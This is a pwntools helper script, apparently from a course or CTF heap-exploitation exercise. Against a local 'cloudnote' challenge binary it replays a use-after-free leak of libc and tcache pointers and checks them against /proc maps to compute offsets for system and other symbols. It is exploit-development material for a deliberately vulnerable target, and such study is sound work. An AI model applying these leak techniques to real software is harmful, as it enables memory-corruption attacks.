#!/usr/bin/env python3
"""Development probe: measure real heap/libc offsets of the challenge.

This script is NOT part of the final exploit.  It replays the leak phase,
then reads /proc/<pid>/maps and /proc/<pid>/mem to print the ground truth
addresses (heap base, libc base, chunk pointers) so that the offsets used in
the final exploit can be verified instead of guessed.
"""
from pwn import *

context.log_level = "error"
context.arch = "amd64"

BIN = "/mnt/f/软件系统与安全/_exp2_work/2b_design/src/challenge/cloudnote"
LIBC = "/lib/x86_64-linux-gnu/libc.so.6"

elf = ELF(BIN, checksec=False)
libc = ELF(LIBC, checksec=False)


def start():
    return process(BIN)


def create(io, idx, size, data):
    io.recvuntil(b"> ")
    io.sendline(b"1")
    io.recvuntil(b"slot> ")
    io.sendline(str(idx).encode())
    io.recvuntil(b"size> ")
    io.sendline(str(size).encode())
    io.recvuntil(b"data> ")
    io.send(data)


def show(io, idx, size):
    io.recvuntil(b"> ")
    io.sendline(b"3")
    io.recvuntil(b"slot> ")
    io.sendline(str(idx).encode())
    io.recvuntil(b"content: ")
    return io.recvn(size)


def delete(io, idx):
    io.recvuntil(b"> ")
    io.sendline(b"4")
    io.recvuntil(b"slot> ")
    io.sendline(str(idx).encode())


def maps(pid):
    out = {}
    with open("/proc/%d/maps" % pid) as f:
        for line in f:
            line = line.strip()
            parts = line.split()
            if len(parts) < 6:
                continue
            rng, perms, off, dev, inode, name = parts[0], parts[1], parts[2], parts[3], parts[4], parts[5]
            lo, hi = [int(x, 16) for x in rng.split("-")]
            if name == "[heap]":
                out.setdefault("heap", lo)
            if name.endswith("libc.so.6"):
                out.setdefault("libc", lo)
    return out


def read_mem(pid, addr, n):
    with open("/proc/%d/mem" % pid, "rb") as f:
        f.seek(addr)
        return f.read(n)


io = start()
pid = io.pid
info("pid = %d", pid)

create(io, 0, 0x4f0, b"A" * 0x4f0)
create(io, 1, 0x18, b"B" * 0x18)
create(io, 2, 0x18, b"C" * 0x18)

notes = elf.sym["notes"]
raw = read_mem(pid, notes, 16 * 16)
ptr = {}
for i in range(16):
    size, data = u64(raw[i * 16:i * 16 + 8]), u64(raw[i * 16 + 8:i * 16 + 16])
    if data:
        ptr[i] = data
        print("notes[%d] size=0x%x data=%#x" % (i, size, data))

delete(io, 0)
leak_unsorted = show(io, 0, 0x4f0)
fd = u64(leak_unsorted[0:8])
bk = u64(leak_unsorted[8:16])
print("unsorted fd=%#x bk=%#x" % (fd, bk))

delete(io, 2)
leak_tcache = show(io, 2, 0x18)
tc_fd = u64(leak_tcache[0:8])
tc_key = u64(leak_tcache[8:16])
print("tcache fd=%#x key=%#x  (decoded = %#x)" % (tc_fd, tc_key, tc_fd << 12))

m = maps(pid)
print("maps heap_base=%#x libc_base=%#x" % (m["heap"], m["libc"]))
print("delta: A(0) - heap = %#x" % (ptr[0] - m["heap"]))
print("delta: B(1) - heap = %#x" % (ptr[1] - m["heap"]))
print("delta: C(2) - heap = %#x" % (ptr[2] - m["heap"]))
print("heap_base(leak<<12) = %#x  (match=%s)" % (tc_fd << 12, (tc_fd << 12) == m["heap"]))
print("tcache key - heap = %#x" % (tc_key - m["heap"]))
print("unsorted fd - libc = %#x" % (fd - m["libc"]))
print("unsorted bk - libc = %#x" % (bk - m["libc"]))
print("libc system = %#x (off %#x)" % (m["libc"] + libc.sym["system"], libc.sym["system"]))
print("libc free   = %#x (off %#x)" % (m["libc"] + libc.sym["free"], libc.sym["free"]))
print("libc putchar= %#x (off %#x)" % (m["libc"] + libc.sym["putchar"], libc.sym["putchar"]))
print("libc main_arena guess = %#x (off %#x)" % (fd - 0x60, fd - 0x60 - m["libc"]))

io.close()
